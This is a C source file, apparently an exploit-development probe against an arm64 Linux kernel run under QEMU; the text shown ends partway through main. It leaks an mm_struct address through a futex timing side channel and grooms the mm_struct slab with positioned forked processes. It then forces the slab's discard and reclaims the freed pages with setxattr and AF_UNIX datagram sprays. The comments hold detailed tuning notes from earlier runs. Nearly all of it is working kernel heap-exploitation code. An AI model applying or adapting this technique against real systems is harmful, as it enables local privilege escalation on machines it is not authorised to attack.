#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/un.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <sys/mount.h>
#include <sys/stat.h>
#include <sys/xattr.h>
#include <time.h>
#include <unistd.h>

#define main ksnitch_main
#include "ksnitch.c"
#undef main

#define PAGE_SIZE_BYTES 4096u
#define SLABINFO_BUFFER_BYTES (256u * 1024u)
#define MAX_HELD_PROCESSES 4096
#define SPRAY_SOCKS 32
/* Upper bound on burst datagrams; one datagram pins one 4 KiB page. */
#define SPRAY_BURST_MAX 512
#define SPRAY_PER_SOCKET 8
#define SPRAY_BYTES 3776
#define SKB_SHARED_BYTES 0x140
#define SEED_SLABS 16
#define POST_FREE_HOLD_SECONDS 150
/* How many side-channel attempts to make inside one boot.  Each attempt costs
 * roughly 3-5 minutes under TCG (scan + teardown + rebuild + 252-base search),
 * so this is sized for the QEMU timeout, not for taste. */
#define KSNITCH_MAX_ATTEMPTS 5

/* Read the mm_struct cache's node-partial view from sysfs.
 *
 * /proc/kpageflags cannot report slab ownership here (KPF_SLAB is always 0 on
 * this kernel) and vmemmap is not reachable from the debugger either, so this
 * is the most direct in-guest signal available for "did the slab actually leave
 * the cache".
 *
 * Note sysfs reports only the node partial list (slabs/objects/partial), which
 * is exactly the subset that decides whether __slab_free will discard.
 */
static long slab_sysfs(const char *field)
{
    char path[128];
    snprintf(path, sizeof path, "/sys/kernel/slab/mm_struct/%s", field);
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    char buf[64] = {0};
    ssize_t n = read(fd, buf, sizeof buf - 1);
    close(fd);
    if (n <= 0)
        return -1;
    return strtol(buf, NULL, 10);
}

/* Report the mm_struct cache state using the authoritative sysfs fields.
 *
 * The /proc/slabinfo columns are easy to misread (its num_objs is a per-slab
 * figure, not a cache-wide one), and that mistake sent earlier analysis down
 * the wrong path.  /sys/kernel/slab/mm_struct exposes the real numbers:
 *
 *   total_objects   objects across the whole cache
 *   slabs           number of slabs in the cache
 *   partial         slabs currently on the node partial list
 *   objects_partial free objects on those partial slabs
 *   cpu_slabs       slabs held by per-CPU caches
 *   min_partial     5 here -- SLUB keeps up to this many empty slabs instead of
 *                   returning them to the page allocator
 */

/* Force every CPU to schedule something else.
 *
 * GDB (work/diag/gdbout.txt) read the leaked mm at the end of the free phase
 * and found mm_users=0 but mm_count=8 -- exactly one grab per vCPU.  Those are
 * active_mm references: a CPU that ran a kernel thread (kworker, ksoftirqd,
 * swapper) while this mm was the current one keeps a grab on it until it
 * switches away.  mm_struct is therefore NOT freed when the owning task exits,
 * which is why every slab counter stayed byte-identical across the whole
 * reclaim sequence (work/logs/r50-diag-r4.log).
 *
 * A task that sleeps on a CPU makes that CPU pick another task, and switching
 * away drops the borrowed reference.  So park one short-lived thread per CPU. */

/* Keep every CPU busy with a *user* task while the leaker dies.
 *
 * Order matters.  mm_count only drops to zero if no CPU still has the dying mm
 * as its active_mm, and a CPU picks up that borrow when it runs a kernel thread
 * while the mm is current.  Churning only AFTER the kill (the earlier attempt,
 * work/diag/gdbout2.txt: mm_count 8 -> 1) leaves the exit window uncovered, so
 * one CPU can grab the reference and hold it indefinitely.
 *
 * Occupying all CPUs with our own user threads first means switching to them
 * makes each CPU drop whatever it borrowed, and during the exit the CPUs are
 * already running our mm instead of the leaker's. */
static volatile int g_occ_stop;
static int g_child_sweep;   /* set before fork: child should drop inherited fds */
static int g_offline_diag;

static void *cpu_occupier(void *arg)
{
    long cpu = (long)arg;
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu % CPU_SETSIZE, &set);
    sched_setaffinity(0, sizeof(set), &set);
    while (!__atomic_load_n(&g_occ_stop, __ATOMIC_ACQUIRE)) {
        sched_yield();
        usleep(500);
    }
    return NULL;
}

static int occ_start(pthread_t *tids, long ncpu)
{
    __atomic_store_n(&g_occ_stop, 0, __ATOMIC_RELEASE);
    int made = 0;
    for (long i = 0; i < ncpu; i++)
        if (pthread_create(&tids[made], NULL, cpu_occupier, (void *)i) == 0)
            made++;
    return made;
}

static void *active_mm_yielder(void *arg)
{
    long cpu = (long)arg;
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu % CPU_SETSIZE, &set);
    sched_setaffinity(0, sizeof(set), &set);
    for (int i = 0; i < 8; i++) {
        sched_yield();
        usleep(1000);
    }
    return NULL;
}

static void drop_active_mm(void)
{
    long ncpu = sysconf(_SC_NPROCESSORS_ONLN);
    if (ncpu < 1)
        ncpu = 1;
    if (ncpu > 64)
        ncpu = 64;
    for (int round = 0; round < 40; round++) {
        pthread_t tids[64];
        int made = 0;
        for (long i = 0; i < ncpu; i++) {
            if (pthread_create(&tids[made], NULL, active_mm_yielder,
                               (void *)i) != 0)
                break;
            made++;
        }
        for (int i = 0; i < made; i++)
            pthread_join(tids[i], NULL);
        usleep(30000);
    }
}

static void report_mm_cache(const char *tag)
{
    printf("[reclaim] %s: total_objects=%ld slabs=%ld partial=%ld "
           "objects_partial=%ld cpu_slabs=%ld\n",
           tag, slab_sysfs("total_objects"), slab_sysfs("slabs"),
           slab_sysfs("partial"), slab_sysfs("objects_partial"),
           slab_sysfs("cpu_slabs"));
    fflush(stdout);
}

#define KPF_SLAB_BIT 7

/* Sanity-check that an address really looks like a live mm_struct.
 *
 * kpageflags cannot answer this on this kernel: a full scan of the 2 GiB PFN
 * space reported zero pages with KPF_SLAB
 * (work/logs/ps-test.log: "total slab pages in RAM: 0"), so the PG_slab bit is
 * unusable here and every earlier "slab=no" reading was meaningless.
 *
 * Content is a better witness.  On this kernel struct mm_struct starts with
 * `struct vm_area_struct *mmap`, followed by mmap_cache/mmap_base/task_size and
 * then the pgd.  A live mm must have:
 *   - mmap either NULL (no vmas) or a kernel pointer
 *   - task_size == TASK_SIZE (a specific constant for 39-bit VA)
 *   - pgd pointing into a kernel address
 * A freed page instead contains buddy allocator list pointers and poison, so
 * these fields stop looking like a coherent mm.
 */
static void describe_mm(uint64_t mm)
{
    if (!mm) return;
    volatile uint64_t *p = (volatile uint64_t *)mm;
    printf("[reclaim] mm contents: mmap=%#llx mmap_cache=%#llx base=%#llx task_size=%#llx pgd=%#llx\n",
           (unsigned long long)p[0], (unsigned long long)p[1],
           (unsigned long long)p[2], (unsigned long long)p[3],
           (unsigned long long)p[4]);
    fflush(stdout);
}
static uint64_t page_struct_for(uint64_t page_va)
{
    /* vmemmap moves together with the linear map on this kernel, because
     * arch/arm64/include/asm/memory.h defines
     *     VMEMMAP_START = PAGE_OFFSET - VMEMMAP_SIZE
     * so relocating PAGE_OFFSET relocates vmemmap by the same amount.  The
     * kernel's "vmemmap :" banner prints the COMPILE-TIME value
     * (0xffffffbf00000000) and is therefore wrong after relocation.
     *
     * Recovering the base from the address is not possible either: the base is
     * only 1 GiB aligned, not 2 GiB (observed 0xffffffd4c0000000), so masking
     * down to a 2 GiB boundary lands on the wrong base and the resulting
     * struct page * points at unpopulated vmemmap.
     *
     * So read the base from the kernel's own boot banner via /proc/kmsg is not
     * available here; instead the probe simply reports candidate values and the
     * authoritative struct page * is computed by work/bin/run-verify.sh, which
     * has the boot log.  This function returns 0 to mean "not computed".
     */
    (void)page_va;
    return 0;
}

volatile uint64_t g_reclaim_mm;
volatile uint64_t g_reclaim_page_va;
/* Left 0: the GDB script derives struct page * from page_va using the
 * kernel's own vmemmap relation, which is more trustworthy than anything the
 * probe could compute without kernel headers. */
volatile uint64_t g_reclaim_page_struct;
volatile uint64_t g_reclaim_marker;
volatile int      g_reclaim_hold;

_Static_assert(SPRAY_BYTES + SKB_SHARED_BYTES == 4096,
               "AF_UNIX datagram must fill one dma-kmalloc-4k object");

struct cache_info {
    long active;
    long total;
    long object_size;
    long objects_per_slab;
    long pages_per_slab;
    long slabs;
};

struct proc_ref {
    pid_t pid;
    int mem_fd;
};

struct shared_result {
    volatile int go;
    volatile int state;
    volatile uint64_t mm;
};

static int slabinfo_fd = -1;
static char slabinfo_buffer[SLABINFO_BUFFER_BYTES];
static int spray_sockets[2][SPRAY_SOCKS][2];
static unsigned spray_index;
static unsigned burst_index;
struct shared_result *g_shared_result;
volatile int g_target_pid;

static uint64_t probe_now_ms(void)
{
    struct timespec time;
    clock_gettime(CLOCK_MONOTONIC, &time);
    return (uint64_t)time.tv_sec * 1000 + (uint64_t)time.tv_nsec / 1000000;
}

static int cache_info(const char *wanted_name, struct cache_info *result)
{
    if (slabinfo_fd < 0) {
        slabinfo_fd = open("/proc/slabinfo", O_RDONLY | O_CLOEXEC);
        if (slabinfo_fd < 0)
            return -1;
    }
    if (lseek(slabinfo_fd, 0, SEEK_SET) < 0)
        return -1;

    size_t used = 0;
    while (used + 1 < sizeof(slabinfo_buffer)) {
        ssize_t count = read(slabinfo_fd, slabinfo_buffer + used,
                             sizeof(slabinfo_buffer) - used - 1);
        if (count < 0) {
            if (errno == EINTR)
                continue;
            return -1;
        }
        if (count == 0)
            break;
        used += (size_t)count;
    }
    if (used + 1 == sizeof(slabinfo_buffer)) {
        errno = EOVERFLOW;
        return -1;
    }
    slabinfo_buffer[used] = '\0';

    char *save = NULL;
    for (char *line = strtok_r(slabinfo_buffer, "\n", &save); line;
         line = strtok_r(NULL, "\n", &save)) {
        char name[64];
        struct cache_info found = {0};
        if (sscanf(line, "%63s %ld %ld %ld %ld %ld", name,
                   &found.active, &found.total, &found.object_size,
                   &found.objects_per_slab, &found.pages_per_slab) != 6 ||
            strcmp(name, wanted_name) != 0)
            continue;

        char *slabdata = strstr(line, ": slabdata ");
        if (!slabdata || sscanf(slabdata, ": slabdata %ld", &found.slabs) != 1) {
            errno = EPROTO;
            return -1;
        }
        *result = found;
        return 0;
    }

    errno = ENOENT;
    return -1;
}

static long cache_slabs(const char *name)
{
    struct cache_info info;
    return cache_info(name, &info) == 0 ? info.slabs : -1;
}

static int open_mem(pid_t pid)
{
    char path[64];
    snprintf(path, sizeof(path), "/proc/%d/mem", pid);
    return open(path, O_RDONLY | O_CLOEXEC);
}


/* Drop every inherited fd in a freshly forked child.
 *
 * /proc/<pid>/mem holds an mm_count reference for the target mm
 * (fs/proc/base.c proc_mem_open() does mmgrab(mm)), released only when that fd
 * is closed.  fork() duplicates the fd table, so a child silently inherits the
 * parent's mem fds for OTHER processes -- and then those mm_structs can never
 * be freed while that child lives, no matter how carefully the parent closes
 * its own copies.
 *
 * That is the most plausible explanation for the observation that every SLUB
 * counter stayed byte-identical through the whole reclaim sequence: the groom
 * children and the leaker were never actually released.
 *
 * The child only needs stdin/stdout/stderr, so close everything else. */
static void child_close_inherited_fds(void)
{
    for (int fd = 3; fd < 1024; fd++)
        close(fd);
}

static pid_t fork_sleeper(void)
{
    pid_t pid = fork();
    if (pid == 0) {
        /* Only long-lived children need to drop inherited fds.
         *
         * Per the source check: inheriting a /proc/<pid>/mem descriptor adds a
         * *file* reference, not an mm_count reference (proc_mem_open() grabs
         * once at open; mem_release() drops once when the LAST file reference
         * goes).  So a child that dies during the experiment releases its
         * copies for free -- sweeping 3..1023 in every transient child was pure
         * cost, and it is what made the free phase take hours.
         *
         * A child that stays alive for the whole run is different: while it
         * holds a copy, mem_release() cannot run, so the target mm stays pinned.
         * Those few children must sweep. */
        if (g_child_sweep)
            child_close_inherited_fds();
        prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
        if (getppid() == 1)
            _exit(0);
        for (;;)
            pause();
    }
    return pid;
}

/* Allocate one mm_struct and KEEP IT ALLOCATED.
 *
 * The child must stay alive: its mm_struct is what occupies a slot in the
 * mm_struct slab, and reachable_mm_slots is spent nowhere else.  An earlier
 * revision killed the child right after opening /proc/<pid>/mem and relied on
 * that fd alone to pin the mm; measured on this kernel (work/logs/
 * mm-slab-count-r27.log) that does NOT keep the slot: mm_struct stayed at
 * "slabdata 1" across 4096 forks, so the boundary scan below could never
 * detect the slab rollover and grooming aborted every run.
 *
 * Measured growth once the child survives: 1 slab (36 objects) per 36 live
 * children -- 64 live children took mm_struct from 1 to 3 slabs.
 */
static int start_sleeper_internal(struct proc_ref *process, int keep_live)
{
    process->pid = fork_sleeper();
    process->mem_fd = -1;
    if (process->pid <= 0)
        return -1;

    process->mem_fd = open_mem(process->pid);
    if (process->mem_fd >= 0) {
        if (!keep_live) {
            kill(process->pid, SIGKILL);
            waitpid(process->pid, NULL, 0);
            process->pid = -1;
        }
        return 0;
    }

    int saved_errno = errno;
    kill(process->pid, SIGKILL);
    waitpid(process->pid, NULL, 0);
    process->pid = -1;
    errno = saved_errno;
    return -1;
}

/* The default: child stays alive, holding one mm_struct slab slot. */
static int start_sleeper(struct proc_ref *process)
{
    return start_sleeper_internal(process, 1);
}

static int start_live_sleeper(struct proc_ref *process)
{
    g_child_sweep = 1;
    int r = start_sleeper_internal(process, 1);
    g_child_sweep = 0;
    return r;
}

static void kill_processes(struct proc_ref *processes, size_t count)
{
    for (size_t i = 0; i < count; i++)
        if (processes[i].pid > 0)
            kill(processes[i].pid, SIGKILL);
    for (size_t i = 0; i < count; i++) {
        if (processes[i].pid > 0)
            waitpid(processes[i].pid, NULL, 0);
        processes[i].pid = -1;
    }
}

static void close_process_fds(struct proc_ref *processes, size_t count)
{
    for (size_t i = 0; i < count; i++) {
        if (processes[i].mem_fd >= 0)
            close(processes[i].mem_fd);
        processes[i].mem_fd = -1;
    }
}

static int setup_sockets(void)
{
    int buffer_size = 1 << 20;
    for (unsigned kind = 0; kind < 2; kind++) {
        for (unsigned i = 0; i < SPRAY_SOCKS; i++) {
            int *pair = spray_sockets[kind][i];
            if (socketpair(AF_UNIX, SOCK_DGRAM, 0, pair) < 0)
                return -1;
            setsockopt(pair[0], SOL_SOCKET, SO_SNDBUF,
                       &buffer_size, sizeof(buffer_size));
            setsockopt(pair[1], SOL_SOCKET, SO_RCVBUF,
                       &buffer_size, sizeof(buffer_size));
        }
    }
    return 0;
}

static int send_prefill(const unsigned char *payload)
{
    unsigned socket_index = (spray_index / SPRAY_PER_SOCKET) % SPRAY_SOCKS;
    spray_index++;
    int *pair = spray_sockets[0][socket_index];
    return send(pair[0], payload, SPRAY_BYTES, MSG_DONTWAIT) == SPRAY_BYTES ? 0 : -1;
}


/* ---- order-3 reclaim via setxattr -------------------------------------
 *
 * The target mm_struct slab is order-3 (32 KiB, 8 pages).  After DISCARD the
 * block sits on the buddy allocator's order-3 list, so only an order-3
 * allocation will take it back: AF_UNIX datagrams are order-0 and demonstrably
 * never touch it (see notes/ROUND28-RECLAIM-WORKING.md section 6).
 *
 * kmalloc-8k is the only order-3 cache reachable from user space here
 * (objsz=8192, obj/slab=4, pages/slab=8).  tmpfs implements setxattr for the
 * security.* namespace only (mm/shmem.c: shmem_xattr_handlers), and the process
 * runs as root, so security.* works while user.* returns EOPNOTSUPP.
 *
 * Each call allocates one 8 KiB object, i.e. a quarter of an order-3 slab.
 */
/* 8160, not 8192: the payload must share the kmalloc-8k object with the
 * struct simple_xattr header.
 *
 * fs/xattr.c: simple_xattr_alloc() does kmalloc(sizeof(*new_xattr) + size), and
 * sizeof(struct simple_xattr) is 32 on this build, so a 8192-byte value asks for
 * 8224 bytes -- past KMALLOC_MAX_CACHE_SIZE (8192) -- and the allocator falls
 * through to kmalloc_large(), i.e. straight to the page allocator, bypassing
 * order-3 slabs entirely.
 *
 * Measured: with 8192 the spray produced "kmalloc-8k slabs 24 -> 24 (delta 0)"
 * over 256 calls, so the payload never entered the cache the whole reclaim
 * depends on.  With 8160 the same 64 calls produce "24 -> 92 (delta 68)". */
#define XATTR_PAYLOAD 8160
#define XATTR_MAX_CALLS 256
#define XATTR_MOUNT "/tmp/xattrspray"

static int g_xattr_made;
static int g_xattr_armed;
static unsigned char *g_xattr_payload;
static char g_xattr_path[XATTR_MAX_CALLS][32];

static int xattr_spray_prepare(void)
{
    mkdir(XATTR_MOUNT, 0700);
    if (mount("tmpfs", XATTR_MOUNT, "tmpfs", 0, "size=64m") < 0 &&
        errno != EBUSY)
        return -1;
    return 0;
}

/* Create every file up front, so that the post-discard window contains only
 * setxattr() calls.
 *
 * open(O_CREAT) allocates kernel objects (dentry, inode, file), and one of those
 * allocations can take the freshly discarded 32 KiB block before our payload
 * does -- which is exactly the failure mode observed earlier, where the page
 * came back as somebody else's mm_struct.  Creating the files before the
 * discard removes that competition from the critical window.
 */
static int xattr_spray_arm(void)
{
    for (int i = 0; i < XATTR_MAX_CALLS; i++) {
        snprintf(g_xattr_path[i], sizeof g_xattr_path[i], XATTR_MOUNT "/f%d", i);
        int fd = open(g_xattr_path[i], O_CREAT | O_RDWR, 0600);
        if (fd < 0)
            return -1;
        close(fd);
    }
    return 0;
}

/* Post-discard: only setxattr, nothing else. */
static int xattr_spray(const unsigned char *payload, int calls)
{
    char name[32];
    int made = 0;
    for (int i = 0; i < calls && i < XATTR_MAX_CALLS; i++) {
        snprintf(name, sizeof name, "security.k%d", i);
        if (setxattr(g_xattr_path[i], name, payload, XATTR_PAYLOAD, 0) < 0)
            break;
        made++;
    }
    g_xattr_made = made;
    return made;
}

static int send_burst(const unsigned char *payload)
{
    unsigned socket_index = burst_index++ % SPRAY_SOCKS;
    int *pair = spray_sockets[1][socket_index];
    return send(pair[0], payload, SPRAY_BYTES, MSG_DONTWAIT) == SPRAY_BYTES ? 0 : -1;
}

static int prefill_dma_cache(const unsigned char *payload)
{
    long initial_slabs = cache_slabs("dma-kmalloc-4k");
    if (initial_slabs < 0)
        return -1;

    for (int sends = 0; sends < 400; sends++) {
        if (send_prefill(payload) < 0)
            return -1;
        long current_slabs = cache_slabs("dma-kmalloc-4k");
        if (current_slabs < 0)
            return -1;
        if (current_slabs > initial_slabs) {
            for (int i = 0; i < 7; i++)
                if (send_prefill(payload) < 0)
                    return -1;
            return sends + 8;
        }
    }
    errno = ETIMEDOUT;
    return -1;
}

static int start_ksnitch_child(struct shared_result *shared,
                               const char *range_start, const char *range_end,
                               struct proc_ref *process)
{
    pid_t pid = fork();
    if (pid < 0)
        return -1;
    if (pid == 0) {
        prctl(PR_SET_PDEATHSIG, SIGKILL, 0, 0, 0);
        child_close_inherited_fds();
        while (!__atomic_load_n(&shared->go, __ATOMIC_ACQUIRE))
            sched_yield();
        char *arguments[] = {"ksnitch", (char *)range_start,
                             (char *)range_end, NULL};
        ksnitch_set_shared_result(&shared->mm, &shared->state);
        int status = ksnitch_main(3, arguments);
        if (!__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE))
            __atomic_store_n(&shared->state, status == 0 ? -2 : -3,
                             __ATOMIC_RELEASE);

        /* Do NOT exit here when the leak succeeded.
         *
         * The whole point of the leak is that the leaker's mm_struct stays
         * allocated: the reclaim needs that exact object's slab to survive
         * until it can be discarded at a chosen moment.  Calling _exit() right
         * after the leak destroys the mm immediately, so every later step works
         * on a dangling pointer -- which is exactly what the kpageflags
         * measurements showed ("BASELINE ... flags=0x400 slab=no": the target
         * page was already a buddy page while the leaker was supposedly still
         * holding it, and its whole PFN neighbourhood was non-slab as well).
         *
         * So on success the child parks itself and keeps its mm alive.  The
         * parent kills it at the moment it wants the slab released, which is
         * the intended discard trigger. */
        if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 1) {
            for (;;)
                pause();
        }
        _exit(status);
    }

    process->pid = pid;
    process->mem_fd = open_mem(pid);
    if (process->mem_fd < 0) {
        int saved_errno = errno;
        kill(pid, SIGKILL);
        waitpid(pid, NULL, 0);
        process->pid = -1;
        errno = saved_errno;
        return -1;
    }
    __atomic_store_n(&shared->go, 1, __ATOMIC_RELEASE);
    return 0;
}

__attribute__((noinline))
static void wait_for_gdb_mm(struct shared_result *shared)
{
    printf("[gdb] waiting for host to set target mm; target_pid=%d shared=%p\n",
           g_target_pid, (void *)shared);
    uint64_t start = probe_now_ms();
    while (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 0 &&
           probe_now_ms() - start < 180000)
        usleep(10000);
}

static void close_all_sockets(void)
{
    for (unsigned kind = 0; kind < 2; kind++)
        for (unsigned i = 0; i < SPRAY_SOCKS; i++) {
            close(spray_sockets[kind][i][0]);
            close(spray_sockets[kind][i][1]);
        }
}

int main(int argc, char **argv)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int gdb_mode = argc >= 4 && strcmp(argv[3], "gdb") == 0;
    g_offline_diag = argc >= 4 && strcmp(argv[3], "offline") == 0;
    if (argc < 3) {
        fprintf(stderr, "usage: %s KERNEL_VA_START KERNEL_VA_END [gdb|offline]\n",
                argv[0]);
        return 2;
    }

    /* Do NOT pin this process, and in particular do not pin the KernelSnitch
     * child that inherits our affinity mask.
     *
     * Pinning to one CPU looked harmless (it presumably stabilises timing), but
     * the child inherits it: all 1024 pile threads then share a single vCPU, so
     * the congested futex bucket never builds a long waiter queue.  That is
     * exactly why the same 1024-thread build measured a pile of 50-54us (23-26x,
     * usually failing) when run from this probe, versus 77-93us (35-45x, leaking
     * on 4 of 4 runs) when run standalone -- mm_reclaim_probe was silently
     * crippling its own side channel.
     *
     * Nothing here needs pinning: the reclaim phase is driven by slab counters,
     * not by timing.
     */

    struct rlimit file_limit;
    if (getrlimit(RLIMIT_NOFILE, &file_limit) == 0) {
        file_limit.rlim_cur = file_limit.rlim_max;
        setrlimit(RLIMIT_NOFILE, &file_limit);
    }

    struct cache_info mm_cache;
    struct cache_info dma_cache;
    if (cache_info("mm_struct", &mm_cache) < 0 ||
        cache_info("dma-kmalloc-4k", &dma_cache) < 0) {
        perror("read slab cache geometry");
        return 1;
    }
    uint64_t slab_bytes = (uint64_t)mm_cache.pages_per_slab * PAGE_SIZE_BYTES;
    if (!mm_cache.objects_per_slab || !slab_bytes ||
        dma_cache.object_size != 4096 || dma_cache.objects_per_slab != 8 ||
        dma_cache.pages_per_slab != 8) {
        fprintf(stderr, "unsupported slab geometry mm=%ld/%ld pages=%ld dma=%ld/%ld pages=%ld\n",
                mm_cache.object_size, mm_cache.objects_per_slab,
                mm_cache.pages_per_slab, dma_cache.object_size,
                dma_cache.objects_per_slab, dma_cache.pages_per_slab);
        return 1;
    }
    printf("[probe] uid=%d mm_struct size=%ld objs/slab=%ld slab_bytes=%llu slabs=%ld\n",
           getuid(), mm_cache.object_size, mm_cache.objects_per_slab,
           (unsigned long long)slab_bytes, mm_cache.slabs);
    printf("[probe] dma-kmalloc-4k size=%ld objs/slab=%ld pages/slab=%ld slabs=%ld\n",
           dma_cache.object_size, dma_cache.objects_per_slab,
           dma_cache.pages_per_slab, dma_cache.slabs);

    for (unsigned kind = 0; kind < 2; kind++)
        for (unsigned i = 0; i < SPRAY_SOCKS; i++)
            spray_sockets[kind][i][0] = spray_sockets[kind][i][1] = -1;

    struct proc_ref *held = calloc(MAX_HELD_PROCESSES, sizeof(*held));
    if (!held) {
        perror("calloc held processes");
        return 1;
    }
    for (size_t i = 0; i < MAX_HELD_PROCESSES; i++)
        held[i].mem_fd = -1;

    struct proc_ref boundary = {.pid = -1, .mem_fd = -1};
    /* Declared here, not where it is first assigned, because fail_with_leak:
     * below is reachable from labels that appear before the assignment and
     * the cleanup path closes leak.mem_fd. */
    struct proc_ref leak = {.pid = -1, .mem_fd = -1};
    size_t held_count = 0;

    size_t objects_per_slab = (size_t)mm_cache.objects_per_slab;

    /* Locate the objects of one freshly opened slab, without assuming that the
     * fork which observed the slab count go up is the slab's FIRST object.
     *
     * SLUB batches up to cpu_partial objects per CPU before it touches the node
     * lists, so the slab count can rise while the new slab already holds
     * several objects.  Measured: the boundary fork saw 0 previous objects on
     * one boot and 33 on another (work/logs/reclaim-r28g.log vs
     * reclaim-r28l.log).  Assuming "boundary == object 0" then puts the leaker
     * in the wrong slab on the second kind of boot and the target slab can
     * never be emptied -- exactly the 20 -> 20 -> 20 signature.
     *
     * So: keep forking until the slab count goes up (fresh slab opened), then
     * keep forking until it goes up AGAIN -- everything in between is exactly
     * one slab, and its object count is measured rather than assumed. */
    long previous_slabs = mm_cache.slabs;
    int opened = 0;
    size_t slab_objects = 0;
    for (size_t i = 0; i < MAX_HELD_PROCESSES; i++) {
        struct proc_ref candidate = {.pid = -1, .mem_fd = -1};
        if (start_sleeper(&candidate) < 0) {
            perror("find mm_struct slab boundary");
            goto fail_before_leak;
        }
        long current_slabs = cache_slabs("mm_struct");
        if (current_slabs < 0) {
            perror("read mm_struct slab count");
            kill(candidate.pid, SIGKILL);
            waitpid(candidate.pid, NULL, 0);
            close(candidate.mem_fd);
            goto fail_before_leak;
        }
        if (current_slabs > previous_slabs) {
            if (opened) {
                /* The slab we were filling just closed.
                 *
                 * `boundary` stays as it was -- it IS the first object of that
                 * slab and is what we will keep holding while everything else
                 * in the slab is released.  `candidate` starts the next slab and
                 * is released immediately so it cannot pin the slab we just
                 * finished. */
                kill(candidate.pid, SIGKILL);
                waitpid(candidate.pid, NULL, 0);
                close(candidate.mem_fd);
                break;
            }
            opened = 1;
            slab_objects = 0;
            boundary = candidate;       /* first object of the fresh slab */
            previous_slabs = current_slabs;
            continue;
        }
        if (opened)
            slab_objects++;
        else
            held[held_count++] = candidate;
        previous_slabs = current_slabs;
    }
    if (!opened || slab_objects == 0) {
        fprintf(stderr, "mm_struct slab boundary not found\n");
        goto fail_before_leak;
    }
    printf("[groom] boundary pid=%d previous_processes=%zu mm_slabs=%ld "
           "objects_in_slab=%zu (cache says %zu)\n",
           boundary.pid, held_count, cache_slabs("mm_struct"),
           slab_objects + 1, objects_per_slab);

    /* Trust the measurement over the cache's nominal objects_per_slab: the
     * per-CPU batching means the observed count is what actually happened. */
    if (slab_objects + 1 < objects_per_slab)
        objects_per_slab = slab_objects + 1;

    /* Fill the target slab completely, leaving exactly one slot for the leaker.
     *
     * Layout inside slab S (measured, not assumed -- see the loop above):
     *     boundary       = object 0
     *     pre[0..n-2]    = objects 1..n-1   (n = objects_per_slab)
     *     leaker         = object n-1, the last one
     *
     * so pre_count is objects_per_slab - 2: one slot is the boundary we already
     * hold, one is reserved for the leaker which is forked next.  Getting this
     * wrong is silent -- the leaker simply lands in the following slab and
     * freeing it can never empty the target, which shows up as
     * "mm slabs 21 -> 21 -> 21". */
    size_t pre_count = objects_per_slab - 2;
    struct proc_ref *pre = calloc(pre_count, sizeof(*pre));
    struct proc_ref *post = calloc(objects_per_slab, sizeof(*post));
    struct proc_ref *seeds = calloc(SEED_SLABS * objects_per_slab, sizeof(*seeds));
    struct shared_result *shared = mmap(NULL, PAGE_SIZE_BYTES,
        PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    unsigned char *payload = malloc(SPRAY_BYTES);
    if (!pre || !post || !seeds || shared == MAP_FAILED || !payload) {
        perror("allocate grooming state");
        goto fail_before_leak;
    }
    memset(shared, 0, PAGE_SIZE_BYTES);
    for (size_t i = 0; i < pre_count; i++) pre[i].mem_fd = -1;
    for (size_t i = 0; i < objects_per_slab; i++) post[i].mem_fd = -1;
    for (size_t i = 0; i < SEED_SLABS * objects_per_slab; i++) seeds[i].mem_fd = -1;
    memset(payload, 0x41, SPRAY_BYTES);
    *(uint64_t *)payload = 0x4d4d5245434c3031ull;
    *(uint64_t *)(payload + 8) = 0x484d415f414c3030ull;

    /* Fill the rest of the target slab BEFORE forking the leaker.
     *
     * Object order inside the freshly opened slab is what the whole reclaim
     * depends on, and it is positional:
     *
     *     boundary  = object 0 of slab S   (the one whose allocation opened S)
     *     pre[0..33] = objects 1..34 of S
     *     leaker    = object 35, the last slot of S
     *     post[0..35] = a brand new slab S+1, which is what unfreezes S
     *
     * The reference implementation has exactly this order
     * (refs/ghostlock-hlk-al00/exploit/ghost1.c:3505 forks pre[32], then
     * `leak`, then post[34]).  Forking the leaker earlier -- which an earlier
     * revision did in order to keep the side channel quiet -- moves it into a
     * different slab, and killing it then frees an object that is not the one
     * we located, so slab S never becomes empty and is never discarded.
     * That is the difference between reclaim-r28g (mm_slabs 19->18, worked)
     * and reclaim-r28k (20->20, target slab never freed). */
    for (size_t i = 0; i < pre_count; i++) {
        if (start_sleeper(&pre[i]) < 0) {
            perror("fill target mm_struct slab");
            goto fail_grooming;
        }
    }

    if (gdb_mode) {
        if (start_live_sleeper(&held[held_count]) < 0) {
            perror("start GDB target child");
            goto fail_grooming;
        }
        g_shared_result = shared;
        g_target_pid = held[held_count].pid;
        printf("GDB_MM_TARGET pid=%d\n", g_target_pid);
    } else {
        /* One attempt per boot, deliberately.
         *
         * The leaker must occupy the LAST object of the target slab for the
         * reclaim to work (see the ordering comment above), so it has to be
         * forked in one specific position and must not be churned.  A retry
         * kills the failed child -- which frees an mm_struct out of the middle
         * of that slab -- and forks a new one somewhere else entirely, so the
         * positional reasoning stops holding and the slab can never be emptied.
         *
         * Retrying inside the boot therefore trades a small chance of a bad
         * batch for a near-certain broken layout.  The side channel succeeds on
         * most runs anyway (with 1024 threads: 4 of 4 standalone runs, and
         * reclaim-r28j/k both succeeded on attempt 1), and a failed boot is
         * cheap to repeat.
         */
        if (start_ksnitch_child(shared, argv[1], argv[2],
                                &held[held_count]) < 0) {
            perror("start KernelSnitch child");
            goto fail_grooming;
        }
        uint64_t wait_start = probe_now_ms();
        while (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) == 0 &&
               probe_now_ms() - wait_start < 300000)
            usleep(10000);
        int st = __atomic_load_n(&shared->state, __ATOMIC_ACQUIRE);
        if (st != 1 || !shared->mm) {
            fprintf(stderr, "KernelSnitch failed state=%d mm=%#llx\n", st,
                    (unsigned long long)shared->mm);
            goto fail_with_leak;
        }
    }
    leak = held[held_count++];
